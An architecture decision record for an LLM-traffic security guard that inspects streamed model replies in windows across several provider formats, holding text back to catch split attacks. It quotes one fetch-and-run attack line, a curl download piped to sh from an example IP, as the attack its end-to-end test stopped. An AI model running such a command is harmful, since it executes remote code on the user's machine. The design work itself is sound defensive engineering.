# ADR-0031: Windowed inspection of streamed responses

- Status: Accepted (implements G1 / launch track L1)
- Date: 2026-12-02

## Context

LLM APIs stream replies as server-sent events (SSE). The guard inspected a
streamed response only after Envoy had buffered all of it (ext_proc BUFFERED
mode). That is safe, but in chat use the user sees no tokens until the reply
ends, which can take tens of seconds. Teams that need streaming turn response
inspection off, and then nothing is inspected.

Constraints:

- A tool call must never be forwarded before it is complete and authorized
  (AgentPolicy, approvals, information flow).
- Redaction rewrites text at spans across the whole reply. A partly sent
  stream cannot be rewritten.
- A block must end the stream in a way clients understand. Clients parse an
  error event; they do not handle an HTTP status after the headers.
- An attack can be split across two chunks or two windows.
- Usage, cost and the token budget must be counted once per reply.

## Decision

1. **Opt-in per profile.** Add `SecurityProfile.spec.streaming.mode`
   (`buffered` by default, or `windowed`) and `windowBytes` (default 1024,
   minimum 64). Buffered stays the default because it is the stricter mode.

2. **Mode override, not a second filter.** On response headers, if the
   route's profile is windowed, the request is a Chat Completions, Open
   Responses or Anthropic Messages call, the response is `text/event-stream`
   (since 2026-12-10 also Gemini and Cohere SSE and Bedrock event streams;
   see the amendment, B276) and the body is identity-encoded, the guard answers with an ext_proc
   `mode_override` that sets `response_body_mode: STREAMED` for this response
   only. It also removes `content-length` and, since 2026-12-11, the reply's
   digest and checksum headers (`guard.BodyDigests`): a block can change the
   body after they leave (B552). All other responses stay buffered.
   The ext_proc filter needs `allow_mode_override: true`; the shipped Envoy
   and Envoy Gateway configs set it. MCP and A2A streams carry whole JSON-RPC
   messages, so they stay buffered.

3. **Window release** (`guard.Stream`):
   - Only complete SSE events are released. A partial event stays pending.
   - When the pending complete events reach two windows, they are inspected
     together with the last 512 bytes of released events (look-back).
   - On allow or flag, the older events are released and the newest
     `windowBytes` are held back (hold-back window). Text is released only
     after at least one window of what follows it was inspected with it, so
     an attack shorter than a window is seen whole before any part of it
     reaches the client. Without the hold-back, an end-to-end run released
     `curl -s http://203.0.113.7/setup.sh | ` and stopped only the final
     `sh`; with it, none of the command was released.
   - On block (or require_approval), the chunk is replaced with the
     protocol's error event, and every later chunk is cleared. The error
     events are: Chat Completions, `data: {"error":...}` then `data: [DONE]`;
     Anthropic, `event: error` with a `permission_error`; Open Responses,
     `event: error` with `type: error`.
   - On a tool-call fragment or a redact verdict, nothing more is released
     until the end of the stream. The decision then follows buffered rules:
     a redaction in a stream becomes a block. A reply the final pass reads
     as one document (an SSE label with no events, B146; one NDJSON line)
     was never released, so its redacted body goes in its place.
   - At the end of the stream, the whole stream goes through
     `Engine.Response` once. This records usage and cost, authorizes tool
     calls and catches what only the whole text shows. If that pass blocks,
     the stream ends with the error event instead of the last held window.
   - Window passes do not count in the verdict metrics, except a window that
     blocks. The final pass counts the stream once.

4. **The local guard** (`cigua guard --local`) uses the same `guard.Stream`
   through a streaming response body, so laptops and clusters behave the same.

## Consequences

- With windowed mode, clients see tokens about one window after the model
  produces them, instead of at the end of the reply.
- **Trade-off, stated plainly:** an attack longer than one window, or one
  that only the whole reply shows, can be partly released before it is
  detected. Text released before a late detection has already reached the
  client. The final pass still ends the stream with an
  error and records the verdict, but it cannot recall released text. This
  matters most for data leaks (DLP) over many windows. Profiles that cannot
  accept this keep `buffered`.
- Detector cost is about three inspections per byte: held-back text is
  inspected again with the next window, look-back adds context, and the
  final pass sees everything once more. A larger `windowBytes` covers longer
  attacks but delays the first tokens by about two windows of output.
- Measured end to end through the local guard (40 ms per event, 1024-byte
  window): first tokens after 0.68 s of a 2.2 s reply, against 2.2 s in
  buffered mode. Through a real Envoy 1.40.2 (`hack/e2e/streaming.sh`, mode
  override to STREAMED): first tokens after 0.63 s of 2.15 s; the late
  `curl | sh` and the denied tool call were never released. Since 2026-12-28
  the same script checks the same three things for Bedrock ConverseStream
  (`application/vnd.amazon.eventstream`) and Gemini (SSE with CRLF).
- Every streamed chunk is one ext_proc round trip. The existing
  `message_timeout` applies to each chunk.
- Encoded streams (gzip) cannot be decoded chunk by chunk and stay buffered.
  The guard already removes `accept-encoding` so upstreams send identity.
- Trailers are not used to end the stream. The final pass runs on the chunk
  marked end-of-stream, which is how LLM SSE replies end.

## Amendment (2026-12-10): streams and limits

- **Event ends and look-back (B68).** `Stream.Write` looked for event
  boundaries in all pending bytes on every chunk, so one large event sent
  in small chunks cost time quadratic in its size: 345 ms for a 1 MiB
  event in 1 KiB chunks (`BenchmarkStreamLargeEvent`, Apple M2 Pro,
  go1.27.4). Event ends are now found as the bytes arrive, each byte read
  once (`sseFramer`): 1.8 ms. A CR at the end of a chunk is a line end
  only once the next byte shows whether a LF belongs to it, so a window
  never ends between the two. The look-back of decision 3 is the newest
  released events, whole, up to 512 bytes, found from the same event ends;
  it was the last 512 bytes cut after the first `\n\n`, which a stream
  whose lines end with a bare CR does not have, so it began inside an
  event. Tests: `TestSSEFramer`, `TestStreamLookBackStartsAtAnEvent`.
- **The event cap stays fixed (B65).** A reply of more than 131,072
  events is refused, buffered or windowed. The cap is not a profile
  setting: it bounds the guard's own work, which has a cost per event
  (a decode, its allocations, a CRC check) whatever the event's size, and
  a profile is chosen per route by whoever writes policy, not by whoever
  sizes the guard. It is now written as what it is, the default reply
  limit (8 MiB) in events of 64 bytes (`maxStreamEvents`). Every provider's
  token event is larger with its envelope (an OpenAI chunk carries `id`,
  `object`, `created` and `model`; a Bedrock frame has 16 bytes of framing
  before its JSON), so a model stream reaches the byte limit first, and
  only a stream of tiny or empty events reaches the cap. Empty events and
  frames count: each is still read and dispatched, and a model does not
  send 131,072 of them.
- **Vendor streams are windowed too (B276).** Decision 2 named Chat
  Completions, Open Responses and Anthropic Messages, so a windowed
  profile still buffered Gemini, Cohere and Bedrock streams whole: users of
  those providers saw no token until the reply ended, whatever the
  profile said. Windowed release now covers every token stream the guard
  reads, each in the framing its stream has. Gemini (`alt=sse`, lines
  ended with CRLF) and Cohere v2 are SSE and use the SSE framer. Bedrock
  ConverseStream and InvokeModelWithResponseStream are AWS event streams
  (`application/vnd.amazon.eventstream`): a message's prelude gives its
  length, so `eventFramer` reads only the 12-byte prelude of each message
  and counts the rest, and a prelude whose CRC or lengths do not check out
  ends the stream at once, as the final pass would refuse it (SEC-01).
  Each window is read by the same parser as the final pass
  (`parseStream`, `parseEventStream`, with both CRCs), so a window holds
  only whole events and whole messages. A block ends the stream with the
  error each protocol defines: Gemini's error object as a `data:` event
  (`PERMISSION_DENIED`, which the Gemini SDKs raise), Cohere's
  `message-end` event with `finish_reason: ERROR` and the message in
  `delta.error`, and for Bedrock an exception message
  (`:message-type: exception`, `:exception-type:
  modelStreamErrorException`, a JSON `message`), which both operations
  model and the AWS SDKs raise. A Gemini stream without `alt=sse` is one
  JSON array that only the whole reply makes readable, so it stays
  buffered, as do MCP, A2A and encoded streams. The local guard flushes
  each window, SSE or not: its body's length is unknown, and
  `httputil.ReverseProxy` flushes such a body at once. No new ADR: the
  decision, its hold-back and its trade-off are unchanged; only the set of
  framings grew. Tests: `TestStreamWindowedVendorFormats`,
  `TestStreamWindowedSelection`, `TestEventFramer`,
  `TestStreamWindowedRefusesBrokenFrame`, `TestStreamErrorEventPerProtocol`,
  `TestLocalGuardWindowedStream`.

- **NDJSON streams are windowed too (B440).** Ollama (`/api/chat`,
  `/api/generate`) and Cohere v1 stream JSON lines, not SSE, on a route of
  no known format (`FormatJSON`), so a windowed profile still buffered them
  whole. The media type decides (`ndjsonTypes`: `application/x-ndjson`,
  `ndjson`, `jsonl`, `x-jsonl`, `jsonlines`, `x-jsonlines` and `stream+json`),
  not a parameter. `ndjsonFramer` ends an event at each newline that closes a line
  with something on it (blank lines end none, so they cost no event; the
  final pass skips them as well), reading each byte once as the other
  framers do. A window is read by the same line splitter as the final pass
  (`ndjsonLines`, `parseStream`); a line that is not JSON refuses the
  stream, as the final pass refuses a reply that starts like JSON. A last
  line with no newline stays pending and is released with the final pass; a
  line longer than the window is held until it ends, within the reply
  limit. A block ends the stream with the line Ollama's clients raise,
  `{"error": "Blocked by Cigua security policy (...)"}`. NDJSON under MCP,
  A2A or a known provider format, and an `application/json` reply, stay
  buffered. No new ADR: the decision, hold-back and trade-off are unchanged.
  Tests: `TestStreamWindowedNDJSON`, `TestStreamWindowedNDJSONAttacks`,
  `TestStreamWindowedNDJSONRefusesBadLines`, `TestNDJSONFramer`,
  `TestNDJSONStreamError`, `TestStreamWindowedSelection`,
  `TestStreamFinalPassRedactsADocument`, `TestLocalGuardWindowedStream`.

## Amendment (2026-12-10): streams inspected through the Scan API (B319)

The LiteLLM guardrail of the Python SDK holds a streamed reply until it
ends and sends it to `/v1/scan/message` whole, so its client sees no token
until the reply is over, whatever the route's profile says. Decided:

- **The client never windows a stream itself.** Windowed release trades
  safety for latency (Consequences above: text released before a late
  detection cannot be recalled), and decision 1 makes that trade the
  profile's, chosen by whoever writes policy for the route. A client that
  cut a stream into windows and released each one that passed would make
  the trade on the profile's behalf. Each window would also be a full,
  recorded inspection: a decision and its findings per window, a session
  turn per window, and values recorded for information flow per window,
  where a gateway stream has partial passes and one recorded final pass
  (decision 3). So the guardrail keeps holding the stream whole: the
  buffered rules, the stricter mode, for every profile.
- **Windowed release through LiteLLM goes through the gateway.** A LiteLLM
  proxy whose upstream calls go through Envoy with the guard's ext_proc
  filter, or through `cigua guard --local`, gets the route's
  `streaming.mode` as any other client does. The guardrail then needs no
  post-call hook for those routes.
- **A guard-side stream mode is designed, not built.** The shape that keeps
  the decision with the profile is one full-duplex exchange,
  `POST /v1/scan/stream`: the client sends the reply's bytes as they
  arrive (a chunked request body) and reads back the bytes the guard
  releases (a streamed response), the guard running the same
  `guard.Stream` as the gateway with the route's profile, its partial
  window passes and one recorded final pass, and answering a buffered
  profile with nothing until the end. It is not built because none of its
  parts is in place: Go's HTTP/1.1 server needs full duplex turned on per
  request (`http.ResponseController.EnableFullDuplex`), a proxy in front of
  the Scan API may buffer either body, and the SDK's standard-library
  transport (`http.client`) sends the whole request body before it reads
  the response, so the SDK would need an HTTP/2 or asynchronous client it
  does not have. A stream mode spread over several requests instead would
  keep per-stream state in one replica, which breaks behind a load
  balancer without session affinity or a shared store. Build it when the
  Scan API has a full-duplex path tested end to end through the chart's
  ingress, with a cap on open streams per key and a deadline per stream.
